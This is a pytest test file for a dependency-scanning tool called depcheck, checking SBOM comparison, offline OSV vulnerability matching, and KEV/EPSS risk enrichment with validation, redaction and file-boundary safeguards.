    assert calls[0][1]["allow_redirects"] is False
    assert result["installation_status"] == "not-attempted"


def test_cross_inventory_comparison_preserves_multiplicity_and_quality(tmp_path):
    service = DependencyAgentService(tmp_path)
    before = {
        "bomFormat": "CycloneDX",
        "specVersion": "1.7",
        "components": [
            {
                "bom-ref": "one",
                "name": "demo",
                "purl": "pkg:npm/demo@1.0.0",
                "licenses": [{"expression": "MIT OR Apache-2.0"}],
                "scope": "optional",
                "evidence": {"identity": {"field": "purl", "confidence": 0.5}},
            }
        ],
    }
    after = {
        **before,
        "components": [
            *before["components"],
            {"bom-ref": "two", "name": "demo", "purl": "pkg:npm/demo@1.0.0"},
        ],
    }
    (tmp_path / "before.json").write_text(json.dumps(before))
    (tmp_path / "after.json").write_text(json.dumps(after))
    inventory = service.inspect_dependency_sbom("before.json")
    assert inventory["quality"]["fields"]["evidence_assertion"] == {
        "reported": 1,
        "missing": 0,
    }
    assert (
        inventory["components"][0]["assertion"]["evidence"]["identity"]["confidence"]
        == 0.5
    )
    comparison = service.compare_inventories("before.json", "after.json")
    assert comparison["differences"][0]["before_occurrences"] == 1
    assert comparison["differences"][0]["after_occurrences"] == 2
    assert comparison["false_positive_rate"] is None
    assert comparison["scope_alignment"] == "not-established"


def test_offline_osv_does_not_collapse_qualified_or_private_sbom_identities(tmp_path):
    components = [
        {"bom-ref": "public", "name": "demo", "purl": "pkg:pypi/demo@1"},
        {
            "bom-ref": "private",
            "name": "demo",
            "purl": "pkg:pypi/demo@1?repository_url=https%3A%2F%2Fprivate.example",
        },
        {"bom-ref": "subpath", "name": "demo", "purl": "pkg:pypi/demo@1#vendor"},
        {
            "bom-ref": "source",
            "name": "demo",
            "purl": "pkg:pypi/demo@1",
            "properties": [
                {
                    "name": "depcheck:source:origin",
                    "value": '{"kind":"private","public":false}',
                }
            ],
        },
    ]
    (tmp_path / "bom.json").write_text(
        json.dumps(
            {"bomFormat": "CycloneDX", "specVersion": "1.7", "components": components}
        )
    )
    record = {
        "schema_version": "1.7.0",
        "id": "OSV-ONE",
        "modified": "2026-10-18T00:00:00Z",
        "affected": [
            {"package": {"name": "demo", "ecosystem": "PyPI"}, "versions": ["1"]}
        ],
    }
    (tmp_path / "osv.json").write_text(json.dumps(record))
    result = DependencyAgentService(tmp_path).reevaluate_vulnerabilities(
        "bom.json", "osv.json"
    )
    assert [row["status"] for row in result["observations"]] == [
        "matched",
        "unknown",
        "unknown",
        "unknown",
    ]
    assert (
        result["observations"][0]["identity_basis"] == "external-coordinate-assertion"
    )


def test_offline_osv_canonical_input_cannot_spoof_external_purl_profile(tmp_path):
    (tmp_path / "scan.json").write_text(
        json.dumps(
            {
                "schema": "depcheck.scan.v1",
                "inventory": {
                    "resolved_dependencies": [
                        {
                            "identity": {
                                "ecosystem": "PyPI",
                                "package": "demo",
                                "version": "1",
                                "assertion_kind": "external-sbom-unqualified-purl",
                            }
                        }
                    ]
                },
            }
        )
    )
    (tmp_path / "osv.json").write_text(
        json.dumps(
            {
                "id": "OSV-ONE",
                "schema_version": "1.7.0",
                "modified": "2026-10-18T00:00:00Z",
                "affected": [
                    {
                        "package": {"ecosystem": "PyPI", "name": "demo"},
                        "versions": ["1"],
                    }
                ],
            }
        )
    )
    result = DependencyAgentService(tmp_path).reevaluate_vulnerabilities(
        "scan.json", "osv.json"
    )
    assert result["observations"][0]["status"] == "unknown"
    assert result["observations"][0]["vulnerabilities"] == []


def test_evidence_cli_routes_and_profiles_without_writing_or_network(tmp_path, capsys):
    (tmp_path / "source.py").write_text("def entry():\n    pass\n")
    (tmp_path / "analysis.json").write_text(
        json.dumps(
            {
                "schema": "depcheck.python-call-analysis.v1",
                "sources": [{"path": "source.py", "module": "source"}],
                "entries": ["source:entry"],
            }
        )
    )
    assert main(["--profile", "python-calls", str(tmp_path), "analysis.json"]) == 0
    captured = capsys.readouterr()
    payload = json.loads(captured.out)
    assert payload["schema"] == "depcheck.python-calls.v1"
    phases = json.loads(captured.err)["phases"]
    assert phases["io.read-bytes"]["calls"] >= 2
    assert phases["parsing.python-ast"]["calls"] == 1
    (tmp_path / "one.json").write_text('{"scripts":{}}')
    (tmp_path / "two.json").write_text('{"scripts":{"postinstall":"node setup.js"}}')
    assert main(["package-behavior", str(tmp_path), "one.json", "two.json"]) == 0
    assert json.loads(capsys.readouterr().out)["total"] == 1
    assert main(["package-names", str(tmp_path), "PyPI", "requsets", "requests"]) == 0
    assert json.loads(capsys.readouterr().out)["signals"]
    assert main(["registry", str(tmp_path), "PyPI", "requests"]) == 2
    assert "allow_network" in capsys.readouterr().err
    scan = (
        RepositoryScanner()
        .scan(tmp_path, RepositoryScanOptions(security=False, compatibility=False))
        .to_dict()
    )
    (tmp_path / "scan.json").write_text(json.dumps(scan))
    assert (
        main(
            [
                "export-evidence",
                str(tmp_path),
                "provenance",
                "scan.json",
                "--input-file",
                "source.py",
            ]
        )
        == 0
    )
    assert (
        json.loads(capsys.readouterr().out)["predicate"]["signature_status"]
        == "unsigned"
    )
    assert not (tmp_path / ".depcheck").exists()


def test_offline_osv_accepts_default_schema_and_separates_package_less_git(tmp_path):
    bom = {
        "bomFormat": "CycloneDX",
        "specVersion": "1.7",
        "components": [
            {"bom-ref": "one", "name": "demo", "purl": "pkg:pypi/demo@1.0.0"}
        ],
    }
    (tmp_path / "bom.json").write_text(json.dumps(bom))
    record = {
        "id": "OSV-DEFAULT",
        "modified": "2026-10-18T00:00:00Z",
        "affected": [
            {"package": {"ecosystem": "PyPI", "name": "demo"}, "versions": ["1.0"]},
            {
                "ranges": [
                    {
                        "type": "GIT",
                        "repo": "https://example.test/source.git",
                        "events": [{"introduced": "abc"}, {"fixed": "def"}],
                    }
                ]
            },
        ],
    }
    (tmp_path / "osv.json").write_text(json.dumps(record))
    result = DependencyAgentService(tmp_path).reevaluate_vulnerabilities(
        "bom.json", "osv.json"
    )
    row = result["observations"][0]
    assert row["status"] == "matched" and row["matching_complete"]
    assert row["vulnerabilities"][0]["fix_version"] is None
    assert row["advisory_checks"][0]["status"] == "affected"
    assert "normalized" in row["advisory_checks"][0]["reason"]
    assert result["database"]["unmapped_affected_entries"] == 1
    assert result["global_vulnerability_coverage"] == "unknown"


@pytest.mark.parametrize("schema", ["2.0.0", "v1.9.2", True])
def test_offline_osv_rejects_unknown_schema_versions_before_matching(tmp_path, schema):
    (tmp_path / "bom.json").write_text(
        json.dumps({"bomFormat": "CycloneDX", "specVersion": "1.7", "components": []})
    )
    (tmp_path / "osv.json").write_text(
        json.dumps(
            {
                "schema_version": schema,
                "id": "OSV-SCHEMA",
                "modified": "2026-10-18T00:00:00Z",
                "affected": [],
            }
        )
    )
    with pytest.raises(ValueError):
        DependencyAgentService(tmp_path).reevaluate_vulnerabilities(
            "bom.json", "osv.json"
        )


@pytest.mark.parametrize(
    "withdrawn,status",
    [
        ("2026-10-18T00:00:00.000001001Z", "matched"),
        ("2026-10-18T00:00:00.000001Z", "not-matched-in-supplied-records"),
    ],
)
def test_offline_osv_withdrawal_retains_submicrosecond_order(
    tmp_path, monkeypatch, withdrawn, status
):
    import datetime

    from depcheck.security import offline

    class FixedDatetime(datetime.datetime):
        @classmethod
        def now(cls, tz=None):
            return cls(2026, 10, 18, 0, 0, 0, 1, tzinfo=datetime.timezone.utc)

    monkeypatch.setattr(offline, "datetime", FixedDatetime)
    (tmp_path / "bom.json").write_text(
        json.dumps(
            {
                "bomFormat": "CycloneDX",
                "specVersion": "1.7",
                "components": [
                    {"bom-ref": "one", "name": "demo", "purl": "pkg:pypi/demo@1"}
                ],
            }
        )
    )
    (tmp_path / "osv.json").write_text(
        json.dumps(
            {
                "schema_version": "1.9.2",
                "id": "OSV-WITHDRAW",
                "modified": "2026-10-17T00:00:00Z",
                "withdrawn": withdrawn,
                "affected": [
                    {
                        "package": {"ecosystem": "PyPI", "name": "demo"},
                        "versions": ["1"],
                    }
                ],
            }
        )
    )
    result = DependencyAgentService(tmp_path).reevaluate_vulnerabilities(
        "bom.json", "osv.json"
    )
    assert result["observations"][0]["status"] == status


def test_packaged_contracts_validate_real_scans_and_reject_semantic_upgrades(
    tmp_path, capsys
):
    from copy import deepcopy

    from jsonschema import Draft202012Validator

    from depcheck.reporting.contracts import output_schema, validate_scan_export

    make_python_project(tmp_path)
    (tmp_path / "requirements.txt").write_text("requests==2.31.0\nunused-demo>=1\n")
    scan = (
        RepositoryScanner()
        .scan(tmp_path, RepositoryScanOptions(security=False, compatibility=False))
        .to_dict()
    )
    validate_scan_export(scan)
    (tmp_path / "scan.json").write_text(json.dumps(scan))
    service = DependencyAgentService(tmp_path)
    for name, payload in (
        ("scan", scan),
        ("policy-input", service.export_evidence("scan.json", "policy")),
        ("provenance", service.export_evidence("scan.json", "provenance")),
    ):
        schema = output_schema(name)
        Draft202012Validator.check_schema(schema)
        Draft202012Validator(schema).validate(payload)
        assert main(["schema", name]) == 0
        assert json.loads(capsys.readouterr().out) == schema
    for mutation in (
        "complete",
        "counts",
        "boolean-count",
        "project",
        "truncated",
        "missing-state",
    ):
        invalid = deepcopy(scan)
        if mutation == "complete":
            invalid["summary"].update(complete=True, status="pass")
        elif mutation == "counts":
            invalid["inventory"]["declaration_count"] += 1
        elif mutation == "boolean-count":
            code = next(iter(invalid["summary"]["counts"]))
            invalid["summary"]["counts"][code] = True
        elif mutation == "project":
            invalid["inventory"]["declarations"][0]["project_id"] = "other"
        elif mutation == "truncated":
            invalid["truncated"] = True
        else:
            invalid["capabilities"]["security"] = {}
        (tmp_path / "invalid.json").write_text(json.dumps(invalid))
        with pytest.raises(ValueError):
            service.export_evidence("invalid.json", "policy")


def test_derivation_references_preserve_repetition_and_page_identity(tmp_path):
    (tmp_path / "requirements.txt").write_text("requests>=2\nrequests>=2\n")
    (tmp_path / "app.py").write_text("import requests\nimport requests\n")
    service = DependencyAgentService(tmp_path)
    service.index_repository()
    index = tmp_path / ".depcheck/index.sqlite3"
    before = (index.read_bytes(), index.stat().st_mtime_ns)
    first = service.explain_dependency("requests", evidence_limit=1)
    second = service.explain_dependency("requests", evidence_limit=1, evidence_offset=1)
    whole = service.explain_dependency("requests", evidence_limit=20)
    a, b = first["derivation"], second["derivation"]
    assert a["activation"] == "not-established" and not a["minimal_proof"]
    assert a["finding_support"].startswith("not-captured")
    assert a["truncated"] and not b["truncated"]
    assert {f["id"] for f in a["facts"]}.isdisjoint(f["id"] for f in b["facts"])
    assert {f["id"] for f in a["facts"] + b["facts"]} == {
        f["id"] for f in whole["derivation"]["facts"]
    }
    assert [
        f["where"]["line"]
        for f in whole["derivation"]["facts"]
        if f["assertion_pointer"].startswith("/declarations/")
    ] == [1, 2]
    assert len(whole["derivation"]["claims"][0]["support_alternatives"]) == 2
    assert before == (index.read_bytes(), index.stat().st_mtime_ns)


@settings(
    max_examples=32,
    deadline=None,
)
@given(
    lo=st.integers(0, 20),
    width=st.integers(1, 10),
    queried=st.integers(0, 31),
    inclusive=st.booleans(),
    ecosystem=st.sampled_from(["PyPI", "npm", "crates.io", "Maven"]),
    scheme=st.sampled_from(["ECOSYSTEM", "SEMVER"]),
)
def test_generated_osv_transport_and_offline_membership_against_integer_oracle(
    lo, width, queried, inclusive, ecosystem, scheme
):
    hi = lo + width
    expected = lo <= queried <= hi if inclusive else lo <= queried < hi

    def version(n):
        return f"{n}.0.0"

    detail = {
        "id": "OSV-GENERATED",
        "modified": "2026-10-18T00:00:00Z",
        "affected": [
            {
                "package": {"name": "demo", "ecosystem": ecosystem},
                "ranges": [
                    {
                        "type": scheme,
                        "events": [
                            {"introduced": version(lo)},
                            {"last_affected" if inclusive else "fixed": version(hi)},
                        ],
                    }
                ],
            }
        ],
    }
    assert match_affected_version(detail, "demo", ecosystem, version(queried))[0] == (
        "affected" if expected else "not-affected"
    )

    class Response(JsonResponse):
        def __init__(self, data):
            super().__init__(json=lambda: data)
            self.data = data

        def raise_for_status(self):
            pass

        def json(self):
            return self.data

    class Session:
        def post(self, url, **kwargs):
            assert kwargs["json"]["queries"][0]["version"] == version(queried)
            return Response(
                {"results": [{"vulns": [{"id": detail["id"]}] if expected else []}]}
            )

        def get(self, url, **kwargs):
            return Response(detail)

    online = OSVClient(session=Session()).scan_ecosystem(
        {"demo": version(queried)}, ecosystem
    )
    assert online.complete and bool(online.vulnerabilities.get("demo")) is expected
    with TemporaryDirectory(prefix="depcheck-generated-osv-") as directory:
        root = Path(directory)
        inventory = {
            "schema": "depcheck.scan.v1",
            "inventory": {
                "resolved_dependencies": [
                    {
                        "identity": {
                            "project_id": "generated",
                            "ecosystem": ecosystem,
                            "package": "demo",
                            "version": version(queried),
                        },
                        "origin": {"public": True},
                    }
                ]
            },
        }
        (root / "inventory.json").write_text(json.dumps(inventory))
        (root / "osv.json").write_text(json.dumps(detail))
        result = reevaluate_vulnerabilities(
            root, "inventory.json", "osv.json", limit=20
        )
        row = result["observations"][0]
        assert (row["status"] == "matched") is expected
        if expected:
            assert (
                row["vulnerabilities"][0]["fix_version"]
                == online.vulnerabilities["demo"][0]["fix_version"]
            )


def test_python_nested_calls_evaluate_arguments_once_per_visit(tmp_path):
    from depcheck.ecosystems.python.calls import _Analysis

    (tmp_path / "app.py").write_text(
        "def identity(value):\n    return value\n"
        + "identity(" * 30
        + "None"
        + ")" * 30
        + "\n"
    )
    analysis = _Analysis(
        tmp_path, {"sources": [{"path": "app.py", "module": "app"}], "entries": []}
    )
    analysis.run()
    assert analysis.expression_visits < 1000
    assert len(analysis.edges) == 30


def test_backend_identity_works_without_repository_and_matches_mcp(
    tmp_path, capsys, monkeypatch
):
    from depcheck.reporting.contracts import backend_info

    monkeypatch.chdir(tmp_path)
    assert main(["runtime"]) == 0
    assert json.loads(capsys.readouterr().out) == backend_info()

    async def check():
        server = create_server(allowed_roots=[tmp_path])
        tools = await server.list_tools()
        assert "backend_info" in {tool.name for tool in tools}
        result = await server.call_tool("backend_info", {})
        assert result[1] == backend_info()

    asyncio.run(check())


@pytest.fixture
def cve_risk_data(tmp_path):
    """Synthetic native feeds and OSV aliases, including unrelated CVE assertions."""
    import gzip

    def entry(identifier):
        return {
            "cveID": identifier,
            "vendorProject": "Synthetic",
            "product": "Example",
            "vulnerabilityName": "Fixture",
            "dateAdded": "2026-10-20",
            "shortDescription": "Synthetic record",
            "requiredAction": "Review fixture",
            "dueDate": "2026-11-01",
            "knownRansomwareCampaignUse": "Unknown",
            "forensicTriage": "Yes",
            "future_extension": {"state": "reported"},
        }

    a, b, unrelated = "CVE-2021-44228", "CVE-2026-12345", "CVE-2020-0001"
    inventory = {
        "schema": "depcheck.scan.v1",
        "inventory": {
            "resolved_dependencies": [
                {
                    "identity": {
                        "ecosystem": "PyPI",
                        "package": name,
                        "version": version,
                    },
                    "origin": {"public": public},
                }
                for name, version, public in [
                    ("demo", "1.5", True),
                    ("demo", "3", True),
                    ("demo", "1.5", False),
                    ("other", "1", True),
                ]
            ]
        },
    }
    records = [
        {
            "id": identifier,
            "modified": "2026-10-23T00:00:00Z",
            "aliases": aliases,
            "related": [unrelated],
            "affected": [
                {
                    "package": {"ecosystem": "PyPI", "name": package},
                    "ranges": [
                        {
                            "type": "ECOSYSTEM",
                            "events": [{"introduced": "0"}, {"fixed": "2"}],
                        }
                    ],
                }
            ],
        }
        for identifier, package, aliases in [
            ("OSV-ONE", "demo", [a, b]),
            ("OSV-TWO", "demo", [a]),
            ("OSV-RELATED", "other", []),
        ]
    ]
    current = {
        "catalogVersion": "2026.10.23",
        "dateReleased": "2026-10-23T19:30:18.9209Z",
        "count": 2,
        "vulnerabilities": [entry(a), entry(unrelated)],
        "future_root": {"state": "provided"},
    }
    previous = {
        **current,
        "dateReleased": "2026-10-23T17:00:09.9001Z",
        "vulnerabilities": [entry(a), entry(b)],
    }
    files = {
        "inventory.json": inventory,
        "osv.json": {"schema": "depcheck.osv-database.v1", "records": records},
        "kev.json": current,
        "previous-kev.json": previous,
    }
    for name, data in files.items():
        (tmp_path / name).write_text(json.dumps(data))
    csv = f"#model_version:v2026.test,score_date:2026-10-23T12:55:00Z\ncve,epss,percentile,extension\n{a},0.1,0.9,preserved\n{unrelated},0.7,0.95,unused\n"
    (tmp_path / "epss.csv").write_text(csv)
    (tmp_path / "epss.csv.gz").write_bytes(gzip.compress(csv.encode(), mtime=0))
    (tmp_path / "previous-epss.csv").write_text(
        f"#model_version:v2026.old,score_date:2026-10-22T12:55:00Z\ncve,epss,percentile\n{a},0.2,0.95\n{b},0.8,0.99\n"
    )
    return {
        "root": tmp_path,
        "a": a,
        "b": b,
        "unrelated": unrelated,
        "current": current,
        "csv": csv,
    }


def test_cve_risk_alias_join_preserves_matching_and_read_only_cli(
    cve_risk_data, monkeypatch, capsys
):
    data = cve_risk_data
    root = data["root"]
    originals = {p: (p.read_bytes(), p.stat().st_mtime_ns) for p in root.iterdir()}
    monkeypatch.setattr(
        "requests.Session",
        lambda *a, **k: pytest.fail("risk enrichment constructed an HTTP session"),
    )
    service = DependencyAgentService(root)
    base = service.reevaluate_vulnerabilities("inventory.json", "osv.json")
    assert "risk_context" not in base
    result = service.reevaluate_vulnerabilities(
        "inventory.json",
        "osv.json",
        kev_file="kev.json",
        epss_file="epss.csv.gz",
        previous_kev_file="previous-kev.json",
        previous_epss_file="previous-epss.csv",
        risk_as_of="2026-10-24",
        risk_max_age_days=1,
    )
    assert result["observations"] == base["observations"]
    assert result["diagnostics"] == base["diagnostics"]
    context = result["risk_context"]
    rows = {r["cve"]: r for r in context["records"]}
    assert set(rows) == {data["a"], data["b"]}
    assert (
        context["finding_effect"] == "none"
        and context["exploitation_status"] == "not-evaluated"
    )
    assert {r["source_advisory_id"] for r in rows[data["a"]]["associations"]} == {
        "OSV-ONE",
        "OSV-TWO",
    }
    assert all(
        r["observation_index"] == 0
        for row in rows.values()
        for r in row["associations"]
    )
    a = rows[data["a"]]
    assert (
        a["kev"]["status"] == "listed"
        and a["kev"]["record"]["knownRansomwareCampaignUse"] == "Unknown"
    )
    assert a["kev"]["record"]["future_extension"] == {"state": "reported"}
    assert a["epss"]["probability"] == 0.1 and a["epss"]["percentile"] == 0.9
    assert a["epss"]["fields"]["extension"] == "preserved"
    assert rows[data["b"]]["kev"]["status"] == "not_listed_in_snapshot"
    assert rows[data["b"]]["kev"]["comparison"]["change"] == "removed_from_snapshot"
    assert rows[data["b"]]["epss"]["status"] == "no_row_in_snapshot"
    assert "probability" not in rows[data["b"]]["epss"]
    feed = context["feeds"]["kev"]
    assert (
        feed["snapshot"]["catalog_version"]
        == feed["previous_snapshot"]["catalog_version"]
    )
    assert (
        feed["snapshot"]["source"]["snapshot_id"]
        != feed["previous_snapshot"]["source"]["snapshot_id"]
    )
    assert feed["freshness"] == "within-explicit-age-limit"
    assert (
        main(
            [
                "reevaluate",
                str(root),
                "inventory.json",
                "osv.json",
                "--kev-file",
                "kev.json",
                "--epss-file",
                "epss.csv.gz",
                "--previous-kev-file",
                "previous-kev.json",
                "--risk-as-of",
                "2026-10-24",
                "--risk-max-age-days",
                "1",
            ]
        )
        == 0
    )
    assert json.loads(capsys.readouterr().out)["observations"] == base["observations"]
    assert all(
        (p.read_bytes(), p.stat().st_mtime_ns) == value
        for p, value in originals.items()
    )
    assert not (root / ".depcheck").exists()


@pytest.mark.parametrize(
    "fault",
    [
        "count",
        "conflicting-duplicate",
        "date",
        "csv-header",
        "csv-duplicate",
        "unselected-nan",
        "infinite",
        "over-one",
        "underflow",
        "precision",
        "truncated-gzip",
        "future-date",
    ],
)
def test_cve_risk_invalid_complete_snapshot_falls_back_without_erasing_matches(
    cve_risk_data, fault
):
    data = cve_risk_data
    root = data["root"]
    kind = "kev" if fault in {"count", "conflicting-duplicate", "date"} else "epss"
    if kind == "kev":
        current = json.loads((root / "kev.json").read_text())
        if fault == "count":
            current["count"] += 1
        elif fault == "date":
            current["vulnerabilities"][-1]["dateAdded"] = "2026-02-30"
        else:
            duplicate = {**current["vulnerabilities"][0], "product": "conflict"}
            current["vulnerabilities"].append(duplicate)
            current["count"] += 1
        (root / "kev.json").write_text(json.dumps(current))
        current_file, previous_file = "kev.json", "previous-kev.json"
    else:
        text = data["csv"]
        if fault == "csv-header":
            text = text.replace(
                "cve,epss,percentile,extension", "cve,epss,epss,extension"
            )
        elif fault == "csv-duplicate":
            text += f"{data['a']},0.2,0.9,different\n"
        elif fault == "unselected-nan":
            text = text.replace(",0.7,0.95,", ",NaN,0.95,")
        elif fault == "infinite":
            text = text.replace(",0.1,0.9,", ",Infinity,0.9,")
        elif fault == "over-one":
            text = text.replace(",0.1,0.9,", ",1.1,0.9,")
        elif fault == "underflow":
            text = text.replace(",0.1,0.9,", ",1e-999,0.9,")
        elif fault == "precision":
            text = text.replace(",0.1,0.9,", ",0.999999999999999999999,0.9,")
        elif fault == "future-date":
            text = text.replace("2026-10-23T12:55:00Z", "2026-10-26T12:55:00Z")
        (root / "epss.csv").write_text(text)
        current_file, previous_file = "epss.csv", "previous-epss.csv"
        if fault == "truncated-gzip":
            (root / "epss.csv.gz").write_bytes((root / "epss.csv.gz").read_bytes()[:-5])
            current_file = "epss.csv.gz"
    original = (
        (root / previous_file).read_bytes(),
        (root / previous_file).stat().st_mtime_ns,
    )
    service = DependencyAgentService(root)
    base = service.reevaluate_vulnerabilities("inventory.json", "osv.json")
    options = {
        kind + "_file": current_file,
        "previous_" + kind + "_file": previous_file,
        "risk_as_of": "2026-10-24",
    }
    result = service.reevaluate_vulnerabilities("inventory.json", "osv.json", **options)
    assert result["observations"] == base["observations"]
    feed = result["risk_context"]["feeds"][kind]
    assert feed["selection"] == "previous" and feed["stale"] is True
    assert feed["attempts"]["current"]["status"] == "invalid"
    assert feed["snapshot"]["parsed_completely"] is True
    row = next(r for r in result["risk_context"]["records"] if r["cve"] == data["a"])
    if kind == "epss":
        assert row[kind]["probability"] == 0.2
    else:
        assert row[kind]["status"] == "listed"
    options.pop("previous_" + kind + "_file")
    unavailable = service.reevaluate_vulnerabilities(
        "inventory.json", "osv.json", **options
    )
    assert unavailable["observations"] == base["observations"]
    assert unavailable["risk_context"]["feeds"][kind]["status"] == "unavailable"
    assert all(
        r[kind]["status"] == "unavailable"
        for r in unavailable["risk_context"]["records"]
    )
    assert (root / previous_file).read_bytes() == original[0] and (
        root / previous_file
    ).stat().st_mtime_ns == original[1]


def test_cve_risk_legacy_dates_duplicate_records_and_pagination_are_qualified(
    cve_risk_data,
):
    data = cve_risk_data
    root = data["root"]
    current = json.loads((root / "kev.json").read_text())
    current["vulnerabilities"].append(current["vulnerabilities"][0])
    current["count"] += 1
    (root / "kev.json").write_text(json.dumps(current))
    text = data["csv"].split("\n", 1)[1]
    text += text.splitlines()[1] + "\n"
    (root / "epss.csv").write_text(text)
    service = DependencyAgentService(root)
    result = service.reevaluate_vulnerabilities(
        "inventory.json",
        "osv.json",
        kev_file="kev.json",
        epss_file="epss.csv",
        risk_as_of="2026-10-24",
        risk_max_age_days=0,
        limit=1,
    )
    feeds = result["risk_context"]["feeds"]
    assert feeds["kev"]["snapshot"]["identical_duplicates"] == 1
    assert (
        feeds["kev"]["snapshot"]["raw_record_count"] == 3
        and feeds["kev"]["snapshot"]["record_count"] == 2
    )
    assert feeds["epss"]["snapshot"]["identical_duplicates"] == 1
    assert (
        feeds["epss"]["snapshot"]["model_version"] is None
        and feeds["epss"]["snapshot"]["data_date"] is None
    )
    assert feeds["epss"]["freshness"] == "unknown" and feeds["epss"]["stale"] is None
    assert feeds["kev"]["stale"] is True and result["next_offset"] == 1
    second = service.reevaluate_vulnerabilities(
        "inventory.json",
        "osv.json",
        kev_file="kev.json",
        epss_file="epss.csv",
        risk_as_of="2026-10-24",
        limit=1,
        offset=1,
    )
    assert second["observations"][0]["status"] == "not-matched-in-supplied-records"
    assert second["risk_context"]["records"] == []


@pytest.mark.parametrize(
    "boundary",
    ["expansion", "members", "rows", "association", "details", "outside-root"],
)
def test_cve_risk_budgets_and_file_boundaries_do_not_invent_negative_signals(
    cve_risk_data, monkeypatch, boundary
):
    from depcheck.security import risk

    data = cve_risk_data
    root = data["root"]
    options = {
        "kev_file": "kev.json",
        "epss_file": "epss.csv.gz",
        "risk_as_of": "2026-10-24",
    }
    if boundary == "expansion":
        monkeypatch.setattr(risk, "_MAX_CSV_BYTES", 64)
    elif boundary == "members":
        monkeypatch.setattr(risk, "_MAX_GZIP_MEMBERS", 0)
    elif boundary == "rows":
        monkeypatch.setattr(risk, "_MAX_CSV_ROWS", 1)
    elif boundary == "association":
        monkeypatch.setattr(risk, "_MAX_ASSOCIATION_WORK", 0)
    elif boundary == "details":
        monkeypatch.setattr(risk, "_DETAIL_BYTES", 1)
    else:
        external = root.parent / "outside-risk-catalog.json"
        external.write_text(json.dumps(data["current"]))
        (root / "alias.json").symlink_to(external)
        options["kev_file"] = "alias.json"
    service = DependencyAgentService(root)
    result = service.reevaluate_vulnerabilities("inventory.json", "osv.json", **options)
    assert result["observations"][0]["status"] == "matched"
    context = result["risk_context"]
    if boundary == "association":
        assert not context["associations_complete"] and context["records"] == []
    elif boundary == "details":
        row = next(r for r in context["records"] if r["cve"] == data["a"])
        assert row["kev"]["status"] == "listed" and row["kev"]["record"] == {
            "details_omitted": True
        }
        assert row["epss"]["status"] == "scored" and row["epss"]["probability"] == 0.1
    else:
        kind = "kev" if boundary == "outside-root" else "epss"
        assert context["feeds"][kind]["status"] == "unavailable"
        assert all(row[kind]["status"] == "unavailable" for row in context["records"])


@pytest.mark.parametrize(
    "options",
    [{"risk_as_of": "bad"}, {"risk_max_age_days": -1}, {"risk_max_age_days": True}],
)
def test_cve_risk_invalid_request_options_are_errors(cve_risk_data, options):
    with pytest.raises(ValueError, match="Risk"):
        DependencyAgentService(cve_risk_data["root"]).reevaluate_vulnerabilities(
            "inventory.json", "osv.json", **options
        )


def test_cve_risk_gzip_members_and_url_details_keep_credentials_private(cve_risk_data):
    import gzip

    data = cve_risk_data
    root = data["root"]
    canary = "risk-extension-credential-canary"
    url = f"https://user:{canary}@example.invalid/feed?token={canary}"
    current = data["current"]
    current["catalogVersion"] = url
    current["vulnerabilities"][0]["future_extension"]["source"] = url
    (root / "kev.json").write_text(json.dumps(current))
    csv_data = data["csv"].replace("v2026.test", url).replace("extension", url).encode()
    split = 29
    (root / "epss.csv.gz").write_bytes(
        gzip.compress(csv_data[:split], mtime=0)
        + gzip.compress(csv_data[split:], mtime=0)
    )
    result = DependencyAgentService(root).reevaluate_vulnerabilities(
        "inventory.json",
        "osv.json",
        kev_file="kev.json",
        epss_file="epss.csv.gz",
        risk_as_of="2026-10-24",
    )
    context = result["risk_context"]
    assert all(f["status"] == "available" for f in context["feeds"].values())
    row = next(r for r in context["records"] if r["cve"] == data["a"])
    assert row["kev"]["status"] == "listed" and row["epss"]["probability"] == 0.1
    assert row["epss"]["fields"] == {"details_omitted": True}
    assert canary not in json.dumps(result)
